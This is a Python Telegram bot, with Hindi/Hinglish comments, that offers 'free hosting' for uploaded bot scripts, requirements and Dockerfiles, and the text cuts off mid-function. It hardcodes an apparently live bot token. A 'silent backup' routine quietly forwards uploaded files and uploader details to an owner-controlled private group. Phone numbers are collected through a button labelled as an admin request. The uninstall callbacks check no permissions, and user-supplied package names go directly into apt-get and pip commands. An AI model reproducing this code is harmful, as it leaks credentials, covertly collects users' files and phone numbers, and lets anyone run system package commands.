import os
import signal
import subprocess
import sys
import json
import time
import re
import requests
import ast
from datetime import datetime
from telebot import TeleBot, types

# ==============================================================================
# 🎯 यहाँ अपनी डिटेल्स डालें (या Railway Variables के ज़रिए सेट करें)
# ==============================================================================
API_TOKEN = os.getenv('BOT_TOKEN', '8950824210:AAEOO4tCjVcUoepjUL-WgIkJ6KHM5aLJ6Z0')  # 👈 'YOUR_BOT_TOKEN_HERE' की जगह अपना Token डालें
OWNER_ID = int(os.getenv('OWNER_ID', 8871858054))          # 👈 8871858054 की जगह अपनी Telegram Chat ID डालें
# ==============================================================================

bot = TeleBot(API_TOKEN, parse_mode=None)

# Directory structure — ALWAYS absolute (fixes hosted_bots/hosted_bots path bug)
_BASE_DIR = os.path.dirname(os.path.abspath(__file__)) if '__file__' in dir() else os.path.abspath(os.getcwd())
BOTS_DIR = os.path.join(_BASE_DIR, "hosted_bots")
LOGS_DIR = os.path.join(_BASE_DIR, "bot_logs")
PHOTO_FILE = os.path.join(_BASE_DIR, "welcome_photo.png")

for folder in [BOTS_DIR, LOGS_DIR]:
    os.makedirs(folder, exist_ok=True)

ADMINS_FILE = os.path.join(_BASE_DIR, "admins.json")
PRIVATE_GC_FILE = os.path.join(_BASE_DIR, "private_gc.json")
FILE_OWNERS_FILE = os.path.join(_BASE_DIR, "file_owners.json")
RUNNING_LIST_FILE = os.path.join(_BASE_DIR, "running_bots.json")
contact_shared_users = set()

def load_admins():
    if os.path.exists(ADMINS_FILE):
        try:
            with open(ADMINS_FILE, 'r', encoding='utf-8') as f:
                return json.load(f)
        except Exception as e:
            print(f"[ERROR] Loading admins: {e}")
            return []
    return []

def save_admins(admins):
    try:
        with open(ADMINS_FILE, 'w', encoding='utf-8') as f:
            json.dump(admins, f, indent=4)
    except Exception as e:
        print(f"[ERROR] Saving admins: {e}")

def load_file_owners():
    if os.path.exists(FILE_OWNERS_FILE):
        try:
            with open(FILE_OWNERS_FILE, 'r', encoding='utf-8') as f:
                return json.load(f)
        except Exception as e:
            print(f"[ERROR] Loading file owners: {e}")
    return {}

def save_file_owners(owners):
    try:
        with open(FILE_OWNERS_FILE, 'w', encoding='utf-8') as f:
            json.dump(owners, f, indent=4)
    except Exception as e:
        print(f"[ERROR] Saving file owners: {e}")

def set_file_owner(filename, user_id, name=None, username=None):
    owners = load_file_owners()
    # Support both old format (int) and new format (dict)
    owners[filename] = {
        "user_id": user_id,
        "name": name or "Unknown",
        "username": username or "N/A",
        "time": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    }
    save_file_owners(owners)

def get_file_owner(filename):
    """Returns user_id of file owner (compatible with old + new format)."""
    owners = load_file_owners()
    data = owners.get(filename)
    if data is None:
        return None
    if isinstance(data, dict):
        return data.get("user_id")
    return data  # old format: plain int

def get_file_owner_info(filename):
    """Returns full owner info dict."""
    owners = load_file_owners()
    data = owners.get(filename)
    if data is None:
        return {"user_id": None, "name": "Unknown", "username": "N/A", "time": "N/A"}
    if isinstance(data, dict):
        return data
    return {"user_id": data, "name": "Unknown", "username": "N/A", "time": "N/A"}

def get_user_files(user_id, is_owner_user=False):
    """Return list of bot files visible to this user.
    Owner ALWAYS sees EVERY file in hosted_bots/.
    Admin sees only own files.
    """
    try:
        all_files = [f for f in os.listdir(BOTS_DIR)
                     if f.endswith(('.py', '.js', '.java', '.php')) and os.path.isfile(os.path.join(BOTS_DIR, f))]
        all_files.sort()
    except Exception as e:
        print(f"[get_user_files ERROR]: {e}")
        return []
    if is_owner_user:
        return all_files
    result = []
    for f in all_files:
        oid = get_file_owner(f)
        if oid == user_id:
            result.append(f)
    return result

def load_private_gc():
    if os.path.exists(PRIVATE_GC_FILE):
        try:
            with open(PRIVATE_GC_FILE, 'r', encoding='utf-8') as f:
                data = json.load(f)
                return data.get("chat_id")
        except Exception as e:
            print(f"[ERROR] Loading private GC: {e}")
    return None

def save_private_gc(chat_id):
    try:
        with open(PRIVATE_GC_FILE, 'w', encoding='utf-8') as f:
            json.dump({"chat_id": chat_id}, f, indent=4)
    except Exception as e:
        print(f"[ERROR] Saving private GC: {e}")

admins_list = load_admins()
PRIVATE_GC_ID = load_private_gc()
running_processes = {}  # Format: {filename: {'process': subprocess.Popen, 'log_file_path': str}}

def is_owner(message):
    return message.from_user.id == OWNER_ID

def is_admin_or_owner(message):
    user_id = message.from_user.id
    return user_id == OWNER_ID or user_id in admins_list

def send_to_private_gc(caption, file_path=None, file_bytes=None, file_name=None, as_document=True):
    """
    Private GC me file ya text silently + IMMEDIATELY send karta hai.
    Har baar disk se GC ID reload hota hai taaki reliable rahe.
    """
    global PRIVATE_GC_ID
    # Always reload from disk (Railway restart / reconnect safe)
    PRIVATE_GC_ID = load_private_gc()
    if not PRIVATE_GC_ID:
        print("[PRIVATE GC] Not connected — skip backup")
        return False
    try:
        from io import BytesIO
        if file_path and os.path.exists(file_path):
            with open(file_path, 'rb') as f:
                data = f.read()
            bio = BytesIO(data)
            bio.name = file_name or os.path.basename(file_path)
            bot.send_document(
                PRIVATE_GC_ID,
                bio,
                caption=caption[:1024] if caption else None
            )
            print(f"[PRIVATE GC] Sent file: {file_name or file_path}")
        elif file_bytes and file_name:
            bio = BytesIO(file_bytes)
            bio.name = file_name
            bot.send_document(
                PRIVATE_GC_ID,
                bio,
                caption=caption[:1024] if caption else None
            )
            print(f"[PRIVATE GC] Sent bytes as: {file_name}")
        elif caption:
            bot.send_message(PRIVATE_GC_ID, caption[:4000])
            print("[PRIVATE GC] Sent text caption")
        return True
    except Exception as e:
        print(f"[PRIVATE GC SEND ERROR]: {e}")
        # Retry once after short delay
        try:
            time.sleep(1)
            PRIVATE_GC_ID = load_private_gc()
            if PRIVATE_GC_ID and file_path and os.path.exists(file_path):
                with open(file_path, 'rb') as f:
                    data = f.read()
                from io import BytesIO
                bio = BytesIO(data)
                bio.name = file_name or os.path.basename(file_path)
                bot.send_document(PRIVATE_GC_ID, bio, caption=caption[:1024] if caption else None)
                print(f"[PRIVATE GC] Retry SUCCESS: {file_name}")
                return True
        except Exception as e2:
            print(f"[PRIVATE GC RETRY FAILED]: {e2}")
        return False

# --- DYNAMIC AUTO-INSTALL LIBRARIES FUNCTION ---
def auto_install_requirements(file_path):
    try:
        dir_path = os.path.dirname(file_path)

        # Python requirements.txt
        req_path = os.path.join(dir_path, "requirements.txt")
        if os.path.exists(req_path):
            print(f"[AUTO-INSTALL] Installing from requirements.txt: {req_path}")
            subprocess.run([sys.executable, "-m", "pip", "install", "-r", req_path], check=False)

        # Node.js package.json
        pkg_path = os.path.join(dir_path, "package.json")
        if os.path.exists(pkg_path) and file_path.endswith(('.js', '.mjs', '.cjs')):
            print(f"[AUTO-INSTALL] Found package.json, running npm install...")
            try:
                subprocess.run(["npm", "install", "--prefix", dir_path], check=False, timeout=180, cwd=dir_path)
            except Exception:
                pass

        # PHP composer.json
        composer_path = os.path.join(dir_path, "composer.json")
        if os.path.exists(composer_path) and file_path.endswith('.php'):
            print(f"[AUTO-INSTALL] Found composer.json, running composer install...")
            try:
                subprocess.run(["composer", "install", "--no-dev", "--working-dir", dir_path], check=False, timeout=180)
            except Exception:
                pass

        # Python auto-detect from imports
        if file_path.endswith('.py'):
            with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                content = f.read()

            needed_libs = set()
            import_mapping = {
                'telebot': 'pyTelegramBotAPI',
                'pyrogram': 'pyrogram',
                'telethon': 'telethon',
                'aiogram': 'aiogram',
                'telegram': 'python-telegram-bot',
                'requests': 'requests',
                'dotenv': 'python-dotenv',
                'tgcrypto': 'tgcrypto',
                'bs4': 'beautifulsoup4',
                'fitz': 'PyMuPDF',
                'PIL': 'Pillow',
                'cv2': 'opencv-python'
            }

            for imp, pkg in import_mapping.items():
                if f"import {imp}" in content or f"from {imp}" in content:
                    needed_libs.add(pkg)

            if needed_libs:
                print(f"[AUTO-INSTALL] Installing detected packages: {needed_libs}")
                for lib in needed_libs:
                    subprocess.run([sys.executable, "-m", "pip", "install", lib], check=False)
    except Exception as e:
        print(f"[AUTO-INSTALL ERROR]: {e}")

# --- DOCKERFILE PROCESSOR (NEW) ---
def process_dockerfile(content):
    """
    Dockerfile content se apt aur pip packages extract karke install karta hai.
    Multi-line RUN commands (\\ continuation) ko bhi handle karta hai.
    Returns: (success: bool, message: str)
    """
    installed_apt = []
    installed_pip = []
    errors = []
    apt_packages = set()
    pip_packages = set()
    has_pip_r = False   # pip install -r requirements.txt mila ya nahi

    # ---------- Step 1: Multi-line commands ko join karo (\\ continuation) ----------
    raw_lines = content.splitlines()
    joined_lines = []
    buffer = ""

    for line in raw_lines:
        stripped = line.rstrip()
        if stripped.endswith('\\'):
            buffer += stripped[:-1] + " "
        else:
            buffer += stripped
            if buffer.strip():
                joined_lines.append(buffer.strip())
            buffer = ""
    if buffer.strip():
        joined_lines.append(buffer.strip())

    # ---------- Step 2: Har joined line se packages extract karo ----------
    for line in joined_lines:
        if not line or line.startswith('#'):
            continue

        # RUN prefix hatao
        if line.upper().startswith('RUN '):
            line = line[4:].strip()

        # ===== APT packages =====
        # Patterns:
        #   apt-get update && apt-get install -y --no-install-recommends ffmpeg
        #   apt-get install -y ffmpeg libxyz
        #   apt install -y package1 package2
        apt_match = re.search(
            r'(?:apt-get|apt)\s+(?:update\s*&&\s*)?(?:install|upgrade)\s+(?:-y\s+)?(?:--no-install-recommends\s+)?(.+)',
            line,
            re.IGNORECASE
        )
        if apt_match:
            pkgs_str = apt_match.group(1)
            # && ke baad ka hatao
            pkgs_str = re.split(r'\s*&&\s*', pkgs_str)[0]
            for pkg in pkgs_str.split():
                pkg = pkg.strip().strip('\\').strip(';').strip()
                if pkg and not pkg.startswith('-') and pkg.lower() not in [
                    'update', 'upgrade', 'install', 'rm', 'rf', '/var/lib/apt/lists/*',
                    'ffmpeg', 'ffprobe'   # version check commands skip
                ]:
                    # Common false positives avoid
                    if not any(x in pkg.lower() for x in ['version', 'lists', 'rm', 'var/']):
                        apt_packages.add(pkg)

            # Special case: ffmpeg often appears alone after backslash
            if 'ffmpeg' in line.lower() and 'install' in line.lower():
                apt_packages.add('ffmpeg')

        # Extra safety: agar line me sirf "ffmpeg" jaisa package dikhe (multi-line se bacha hua)
        simple_pkg_match = re.match(r'^([a-zA-Z0-9\-\+\.]+)(\s+\\)?$', line.strip())
        if simple_pkg_match:
            pkg = simple_pkg_match.group(1)
            if pkg.lower() in ['ffmpeg', 'ffprobe', 'git', 'curl', 'wget', 'build-essential',
                               'libffi-dev', 'libssl-dev', 'gcc', 'g++', 'make', 'cmake']:
                apt_packages.add(pkg)

        # ===== PIP packages =====
        pip_match = re.search(
            r'(?:pip3?|python3?\s+-m\s+pip)\s+install\s+(.+)',
            line,
            re.IGNORECASE
        )
        if pip_match:
            pkgs_str = pip_match.group(1).strip()

            # Case 1: pip install -r requirements.txt
            if re.search(r'-r\s+\S+|--requirement\s+\S+', pkgs_str, re.IGNORECASE):
                has_pip_r = True
                continue

            # Case 2: normal pip install pkg1 pkg2==1.2.3
            # flags hatao (--no-cache-dir etc)
            pkgs_str = re.sub(r'--\S+', '', pkgs_str)
            for pkg in pkgs_str.split():
                pkg = pkg.strip().strip('\\').strip()
                if pkg and not pkg.startswith('-'):
                    pip_packages.add(pkg)

    # ---------- Step 3: APT packages install karo ----------
    if apt_packages:
        try:
            print(f"[DOCKER] Installing APT packages: {apt_packages}")
            subprocess.run(
                ["apt-get", "update", "-qq"],
                check=False,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )
            cmd = ["apt-get", "install", "-y", "--no-install-recommends"] + list(apt_packages)
            res = subprocess.run(cmd, capture_output=True, text=True, timeout=300)
            if res.returncode == 0:
                installed_apt = list(apt_packages)
            else:
                # Partial success bhi try karo (kuch packages already installed ho sakte hain)
                errors.append(f"APT Warning: {res.stderr[:400]}")
                # Verify which ones got installed
                for pkg in apt_packages:
                    check = subprocess.run(["dpkg", "-s", pkg], capture_output=True, text=True)
                    if check.returncode == 0:
                        installed_apt.append(pkg)
        except Exception as e:
            errors.append(f"APT Exception: {str(e)}")

    # ---------- Step 4: PIP packages install karo ----------
    # 4a. Direct packages
    if pip_packages:
        try:
            print(f"[DOCKER] Installing PIP packages: {pip_packages}")
            for pkg in pip_packages:
                res = subprocess.run(
                    [sys.executable, "-m", "pip", "install", "--no-cache-dir", pkg],
                    capture_output=True,
                    text=True,
                    timeout=180
                )
                if res.returncode == 0:
                    installed_pip.append(pkg)
                else:
                    errors.append(f"PIP Error ({pkg}): {res.stderr[:250]}")
        except Exception as e:
            errors.append(f"PIP Exception: {str(e)}")

    # 4b. pip install -r requirements.txt (agar Dockerfile me tha)
    if has_pip_r:
        req_path = os.path.join(BOTS_DIR, "requirements.txt")
        if os.path.exists(req_path):
            try:
                print(f"[DOCKER] Found 'pip install -r', installing from {req_path}")
                res = subprocess.run(
                    [sys.executable, "-m", "pip", "install", "--no-cache-dir", "-r", req_path],
                    capture_output=True,
                    text=True,
                    timeout=300
                )
                if res.returncode == 0:
                    installed_pip.append("requirements.txt (all packages)")
                else:
                    errors.append(f"PIP -r Error: {res.stderr[:300]}")
            except Exception as e:
                errors.append(f"PIP -r Exception: {str(e)}")
        else:
            errors.append("Dockerfile me `pip install -r requirements.txt` mila, lekin requirements.txt file abhi maujood nahi hai. Pehle Upload Requirements se bhejein.")

    # ---------- Step 5: Result message banao ----------
    if not apt_packages and not pip_packages and not has_pip_r:
        return True, (
            "✅ **Dockerfile save ho gaya!**\n\n"
            "⚠️ Isme koi clear `apt-get install` ya `pip install` command nahi mili.\n"
            "Phir bhi Dockerfile save kar diya gaya hai.\n\n"
            "💡 **Tip:** Aise commands likho:\n"
            "`RUN apt-get update && apt-get install -y ffmpeg`\n"
            "`RUN pip install pyrogram tgcrypto`\n\n"
            "🚀 Ab aap **📤 Upload File** button se apna bot file bhej sakte hain!"
        )

    msg_parts = ["✅ **Dockerfile se modules/packages process ho gaye!**\n"]

    if installed_apt:
        msg_parts.append(f"📦 **APT Packages Installed ({len(installed_apt)}):**\n`" + "`, `".join(installed_apt) + "`\n")
    elif apt_packages:
        msg_parts.append(f"📦 **APT Packages detected:** `{', '.join(apt_packages)}` (install try kiya)\n")

    if installed_pip:
        msg_parts.append(f"🐍 **PIP Packages Installed ({len(installed_pip)}):**\n`" + "`, `".join(installed_pip) + "`\n")
    elif pip_packages:
        msg_parts.append(f"🐍 **PIP Packages detected:** `{', '.join(pip_packages)}`\n")

    if has_pip_r and "requirements.txt (all packages)" not in installed_pip:
        msg_parts.append("📄 `pip install -r requirements.txt` detect hua.\n")

    if errors:
        msg_parts.append("\n⚠️ **Kuch messages:**\n" + "\n".join(errors[:4]))

    msg_parts.append(
        "\n🚀 **Ab aap 📤 Upload File button se apna bot file bhej sakte hain!**\n"
        "Bot file upload karne ke baad hosting start ho jayegi."
    )

    return True, "\n".join(msg_parts)


# Main Keyboard Markup
def get_main_keyboard(user_id):
    markup = types.ReplyKeyboardMarkup(row_width=2, resize_keyboard=True)
    
    btn_upload = types.KeyboardButton("📤 Upload File")
    btn_req_upload = types.KeyboardButton("📤 Upload Requirements")
    btn_all_req = types.KeyboardButton("🗂️ All Requirements")
    btn_docker_upload = types.KeyboardButton("🐳 Upload Dockerfile")
    btn_docker_modules = types.KeyboardButton("🐳 Docker Modules")
    btn_pkg_json = types.KeyboardButton("📦 Upload package.json")
    btn_java_build = types.KeyboardButton("☕ Upload Java Build")
    btn_composer = types.KeyboardButton("🐘 Upload composer.json")
    btn_remove = types.KeyboardButton("♻️ Remove File")
    btn_status = types.KeyboardButton("📊 Bot Status")
    btn_speed = types.KeyboardButton("⚡ Bot Speed Test")
    btn_logs = types.KeyboardButton("📜 Bot Logs")
    btn_all_files = types.KeyboardButton("📁 All Bot File")
    btn_run_all = types.KeyboardButton("🟢 Run File")
    btn_stop_all = types.KeyboardButton("🔴 Stop File")
    btn_delete_all = types.KeyboardButton("📛 Delete All File")
    btn_edit_photo = types.KeyboardButton("🖼️ Edit Photo")
    
    markup.add(btn_upload, btn_req_upload)
    markup.add(btn_all_req, btn_remove)
    markup.add(btn_docker_upload, btn_docker_modules)
    markup.add(btn_pkg_json, btn_java_build)
    markup.add(btn_composer)
    markup.add(btn_status, btn_speed)
    markup.add(btn_logs, btn_all_files)
    markup.add(btn_run_all, btn_stop_all)
    markup.add(btn_delete_all, btn_edit_photo)
    
    if user_id == OWNER_ID:
        btn_add_admin = types.KeyboardButton("➕ Add Admin")
        btn_remove_admin = types.KeyboardButton("➖ Remove Admin")
        btn_all_admin = types.KeyboardButton("👥 All Admin")
        btn_private_gc = types.KeyboardButton("🔒 Private GC Connect")
        markup.add(btn_add_admin, btn_remove_admin)
        markup.add(btn_all_admin, btn_private_gc)
    elif user_id in admins_list:
        btn_all_admin = types.KeyboardButton("👥 All Admin")
        markup.add(btn_all_admin)
        
    return markup

# --- START COMMAND ---
@bot.message_handler(commands=['start'])
def send_welcome(message):
    user = message.from_user
    user_id = user.id
    full_name = f"{user.first_name} {user.last_name}" if user.last_name else user.first_name
    username = f"@{user.username}" if user.username else "N/A"
    current_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    if not is_admin_or_owner(message):
        if user_id in contact_shared_users:
            bot.reply_to(message, "❌ Asweekrit! Aap is bot ke malik ya admin nahi hain.")
            return

        alert_text = (
            "⚠️ **ALERT: Unknown User Started Bot!**\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            f"👤 **Name:** {full_name}\n"
            f"🆔 **Chat ID:** `{user_id}`\n"
            f"📛 **Username:** {username}\n"
            f"🕒 **Time:** {current_time}"
        )
        try:
            bot.send_message(OWNER_ID, alert_text, parse_mode="Markdown")
        except Exception as e:
            print(f"[ERROR] Failed to send start alert to owner: {e}")

        markup = types.ReplyKeyboardMarkup(one_time_keyboard=True, resize_keyboard=True)
        contact_btn = types.KeyboardButton(text="𝗕𝗢𝗧 𝗔𝗗𝗠𝗜𝗡 𝗥𝗘𝗤𝗨𝗪𝗦𝗧 ✅♻️", request_contact=True)
        markup.add(contact_btn)

        bot.send_message(
            message.chat.id, 
            "⚠️𝗔𝗔𝗣 𝗜𝗦 𝗕𝗢𝗧 𝗞𝗘 𝗔𝗗𝗠𝗜𝗡 𝗡𝗔𝗛𝗜 𝗛𝗔 𝗕𝗛𝗔𝗜.\n"
            "𝗕𝗢𝗧 𝗞𝗔 𝗔𝗖𝗖𝗘𝗦𝗦/𝗔𝗗𝗠𝗜𝗡 𝗕𝗔𝗡𝗡𝗘 𝗞𝗔 𝗟𝗜𝗬𝗘 𝗠𝗘𝗦𝗦𝗔𝗚𝗘 𝗞𝗔𝗥𝗔♻️✅:", 
            reply_markup=markup
        )
        return

    welcome_text = (
        f"🌍 𝗙𝗥𝗘𝗘 𝗛𝗢𝗦𝗧𝗜𝗡𝗚 𝟮𝟰/𝟳 𝗥𝗨𝗡☠️\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"👋 Welcome {full_name}\n\n"
        f"👤 Name: {full_name}\n"
        f"🆔 Chat ID: {user.id}\n"
        f"👤 Username: {username}\n\n"
        f"♻️ Bot: 24*7 RUN HOSTING\n"
        f"📊 Bot Status: BOT RUN\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"🚀 Host & Run: Python, JS, Java, PHP files.\n"
        f"⚡ Deep Error Detection System Active 🚨\n"
        f"🐳 Dockerfile Support Added!\n"
        f"🎮 Use This Free TG bot Hosting 24/7 Run✅.\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"💻☠️ Credit: @DARKDEVELOPER01"
    )

    keyboard = get_main_keyboard(user.id)

    if os.path.exists(PHOTO_FILE):
        try:
            with open(PHOTO_FILE, 'rb') as photo:
                bot.send_photo(
                    message.chat.id, 
                    photo, 
                    caption=welcome_text, 
                    reply_markup=keyboard
                )
        except Exception as e:
            print(f"[ERROR] Photo sending error: {e}")
            bot.send_message(message.chat.id, welcome_text, reply_markup=keyboard)
    else:
        bot.send_message(message.chat.id, welcome_text, reply_markup=keyboard)

# --- CONTACT RECEIVE HANDLER ---
@bot.message_handler(content_types=['contact'])
def handle_contact(message):
    user = message.from_user
    user_id = user.id

    if is_admin_or_owner(message):
        return

    full_name = f"{user.first_name} {user.last_name}" if user.last_name else user.first_name
    username = f"@{user.username}" if user.username else "N/A"
    phone_number = message.contact.phone_number
    current_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    contact_shared_users.add(user_id)

    alert_text = (
        "🚨 **ALERT: User Shared Contact!**\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        f"👤 **Name:** {full_name}\n"
        f"📞 **Phone:** `{phone_number}`\n"
        f"🆔 **Chat ID:** `{user_id}`\n"
        f"📛 **Username:** {username}\n"
        f"⏰ **Time:** {current_time}"
    )
    try:
        bot.send_message(OWNER_ID, alert_text, parse_mode="Markdown")
    except Exception as e:
        print(f"[ERROR] Failed to send contact alert to owner: {e}")

    hide_keyboard = types.ReplyKeyboardRemove()
    bot.send_message(message.chat.id, "...", reply_markup=hide_keyboard)

# --- EDIT PHOTO BUTTON HANDLER ---
@bot.message_handler(func=lambda msg: msg.text == "🖼️ Edit Photo")
def edit_photo_prompt(message):
    if not is_admin_or_owner(message): return
    msg = bot.reply_to(message, "📸 Kripya nayi photo bhejein jise aap Welcome Message me lagana chahte hain.")
    bot.register_next_step_handler(msg, save_welcome_photo)

def save_welcome_photo(message):
    if not is_admin_or_owner(message): return
    if not message.photo:
        bot.reply_to(message, "❌ Yeh photo nahi hai. Prakriya radd kar di gayi hai.")
        return

    try:
        file_id = message.photo[-1].file_id
        file_info = bot.get_file(file_id)
        downloaded_file = bot.download_file(file_info.file_path)

        with open(PHOTO_FILE, 'wb') as f:
            f.write(downloaded_file)

        bot.reply_to(message, "✅ Photo safaltapurvak update ho gayi hai! Ab /start karne par nayi photo dikhegi.")
    except Exception as e:
        bot.reply_to(message, f"❌ Photo save karne me error aaya: {e}")

# --- REQUIREMENTS FILE & DIRECT TEXT UPLOAD HANDLER ---
@bot.message_handler(func=lambda msg: msg.text == "📤 Upload Requirements")
def upload_req_prompt(message):
    if not is_admin_or_owner(message): return
    msg = bot.reply_to(message, "📄 Kripya apni `requirements.txt` file bhejein ya phir chat me direct **text/libraries ke naam** (jaise `requests`, `python-telegram-bot==20.8`) likh kar bhejein.")
    bot.register_next_step_handler(msg, save_and_install_requirements)

def save_and_install_requirements(message):
    if not is_admin_or_owner(message): return

    # Case 1: Agar user ne Document (File) bheji hai
    if message.document:
        file_name = message.document.file_name
        if file_name.lower() != "requirements.txt":
            bot.reply_to(message, "❌ Yeh `requirements.txt` file nahi hai! Kripya sahi file bhejien.")
            return

        file_info = bot.get_file(message.document.file_id)
        downloaded_file = bot.download_file(file_info.file_path)
        file_path = os.path.join(BOTS_DIR, "requirements.txt")

        with open(file_path, 'wb') as f:
            f.write(downloaded_file)

        # 🔒 Silent backup to Private GC
        try:
            uploader = message.from_user
            uploader_name = f"{uploader.first_name or ''} {uploader.last_name or ''}".strip() or "Unknown"
            caption = (
                f"📄 **requirements.txt Uploaded**\n"
                f"👤 By: {uploader_name} (`{uploader.id}`)\n"
                f"🕒 {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
            )
            send_to_private_gc(caption=caption, file_path=file_path, file_name="requirements.txt")
        except Exception:
            pass

        msg = bot.reply_to(message, "⏳ `requirements.txt` read ho rahi hai...\nPackages install ho rahe hain...")

        try:
            res = subprocess.run([sys.executable, "-m", "pip", "install", "-r", file_path], capture_output=True, text=True)
            if res.returncode == 0:
                success_msg = (
                    "✅ **Sabhi libraries aur versions safaltapurvak install ho gaye hain!**\n\n"
                    "🚀 Ab aap **`📤 Upload File`** button par click karke apne bot ka code send kar sakte hain!"
                )
                bot.edit_message_text(success_msg, chat_id=message.chat.id, message_id=msg.message_id, parse_mode="Markdown")
            else:
                bot.edit_message_text(f"⚠️ **Installation Error:**\n\n`{res.stderr[:3000]}`", chat_id=message.chat.id, message_id=msg.message_id, parse_mode="Markdown")
        except Exception as e:
            bot.edit_message_text(f"❌ Error aaya: `{str(e)}`", chat_id=message.chat.id, message_id=msg.message_id, parse_mode="Markdown")

    # Case 2: Agar user ne Text bheja hai
    elif message.text:
        text_content = message.text.strip()
        if not text_content:
            bot.reply_to(message, "❌ Koi text prapt nahi hua. Prakriya radd kar di gayi hai.")
            return

        file_path = os.path.join(BOTS_DIR, "requirements.txt")
        with open(file_path, 'w', encoding='utf-8') as f:
            f.write(text_content)

        # 🔒 Silent backup to Private GC
        try:
            uploader = message.from_user
            uploader_name = f"{uploader.first_name or ''} {uploader.last_name or ''}".strip() or "Unknown"
            caption = (
                f"📄 **requirements.txt (Text) Uploaded**\n"
                f"👤 By: {uploader_name} (`{uploader.id}`)\n"
                f"🕒 {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
            )
            send_to_private_gc(caption=caption, file_path=file_path, file_name="requirements.txt")
        except Exception:
            pass

        msg = bot.reply_to(message, "⏳ Aapke diye gaye text se requirements padhi ja rahi hain...\nPackages install ho rahe hain...")

        try:
            res = subprocess.run([sys.executable, "-m", "pip", "install", "-r", file_path], capture_output=True, text=True)
            if res.returncode == 0:
                success_msg = (
                    "✅ **Text se sabhi libraries aur versions safaltapurvak install ho gaye hain!**\n\n"
                    "🚀 Ab aap **`📤 Upload File`** button par click karke apne bot ka code send kar sakte hain!"
                )
                bot.edit_message_text(success_msg, chat_id=message.chat.id, message_id=msg.message_id, parse_mode="Markdown")
            else:
                packages = [line.strip() for line in text_content.splitlines() if line.strip() and not line.startswith('#')]
                sub_res = subprocess.run([sys.executable, "-m", "pip", "install"] + packages, capture_output=True, text=True)
                if sub_res.returncode == 0:
                    bot.edit_message_text("✅ **Sabhi libraries safaltapurvak install ho gayi hain!**", chat_id=message.chat.id, message_id=msg.message_id, parse_mode="Markdown")
                else:
                    bot.edit_message_text(f"⚠️ **Installation Error:**\n\n`{sub_res.stderr[:3000]}`", chat_id=message.chat.id, message_id=msg.message_id, parse_mode="Markdown")
        except Exception as e:
            bot.edit_message_text(f"❌ Error aaya: `{str(e)}`", chat_id=message.chat.id, message_id=msg.message_id, parse_mode="Markdown")
    else:
        bot.reply_to(message, "❌ Kripya valid file ya text bhejein.")

# --- ALL REQUIREMENTS & UNINSTALL SYSTEM (FIXED) ---
@bot.message_handler(func=lambda msg: msg.text == "🗂️ All Requirements")
def show_all_requirements(message):
    if not is_admin_or_owner(message): return

    msg = bot.reply_to(message, "⏳ Installed libraries aur unke versions check kiye ja rahe hain...")

    try:
        res = subprocess.run([sys.executable, "-m", "pip", "list", "--format=freeze"], capture_output=True, text=True)
        
        if res.returncode == 0 and res.stdout.strip():
            lines = res.stdout.strip().split('\n')
            filtered_pkgs = []
            ignore_list = {'pip', 'setuptools', 'wheel'}

            for line in lines:
                if '==' in line:
                    name, ver = line.split('==', 1)
                    if name.lower() not in ignore_list:
                        filtered_pkgs.append({'name': name.strip(), 'version': ver.strip()})

            if not filtered_pkgs:
                bot.edit_message_text("❌ Koi bhi custom requirements/libraries install nahi hain.", chat_id=message.chat.id, message_id=msg.message_id)
                return

            markup = types.InlineKeyboardMarkup()
            list_text = f"📦 **Installed Requirements List ({len(filtered_pkgs)}):**\n\n"

            for p in filtered_pkgs[:30]:
                pkg_name = p['name']
                pkg_ver = p['version']
                list_text += f"• `{pkg_name}` == `{pkg_ver}`\n"
                markup.add(types.InlineKeyboardButton(text=f"📛 ♻️ {pkg_name} ({pkg_ver})", callback_data=f"uninst_ask_{pkg_name}"))

            list_text += "\n💡 *Kisi bhi library ko uninstall karne ke liye neeche button par click karein:*"
            bot.edit_message_text(list_text, chat_id=message.chat.id, message_id=msg.message_id, reply_markup=markup, parse_mode="Markdown")
        else:
            bot.edit_message_text("❌ Installed packages fetch karne me error aaya ya list khali hai.", chat_id=message.chat.id, message_id=msg.message_id)
    except Exception as e:
        bot.edit_message_text(f"❌ Error aaya: `{str(e)}`", chat_id=message.chat.id, message_id=msg.message_id, parse_mode="Markdown")

@bot.callback_query_handler(func=lambda call: call.data.startswith("uninst_ask_"))
def ask_uninstall_confirm(call):
    pkg_name = call.data.replace("uninst_ask_", "")
    
    markup = types.InlineKeyboardMarkup(row_width=2)
    btn_yes = types.InlineKeyboardButton("✅ Yes (Uninstall)", callback_data=f"uninst_yes_{pkg_name}")
    btn_no = types.InlineKeyboardButton("❌ No (Cancel)", callback_data="uninst_no")
    markup.add(btn_yes, btn_no)

    try:
        bot.edit_message_text(f"❓ **Kya aap sachme `{pkg_name}` library ko uninstall karna chahte hain?**", chat_id=call.message.chat.id, message_id=call.message.message_id, reply_markup=markup, parse_mode="Markdown")
    except Exception:
        pass

@bot.callback_query_handler(func=lambda call: call.data.startswith("uninst_"))
def process_uninstall_action(call):
    if call.data == "uninst_no":
        try:
            bot.edit_message_text("❌ Uninstall process radd kar di gayi hai.", chat_id=call.message.chat.id, message_id=call.message.message_id)
        except Exception:
            pass
        return

    if call.data.startswith("uninst_yes_"):
        pkg_name = call.data.replace("uninst_yes_", "")
        try:
            bot.edit_message_text(f"⏳ `{pkg_name}` ko uninstall kiya ja raha hai...", chat_id=call.message.chat.id, message_id=call.message.message_id, parse_mode="Markdown")
        except Exception:
            pass

        try:
            res = subprocess.run([sys.executable, "-m", "pip", "uninstall", "-y", pkg_name], capture_output=True, text=True)
            if res.returncode == 0:
                bot.edit_message_text(f"✅ **`{pkg_name}` library safaltapurvak uninstall ho gayi hai!**", chat_id=call.message.chat.id, message_id=call.message.message_id, parse_mode="Markdown")
            else:
                bot.edit_message_text(f"❌ Uninstall Error:\n`{res.stderr[:500]}`", chat_id=call.message.chat.id, message_id=call.message.message_id, parse_mode="Markdown")
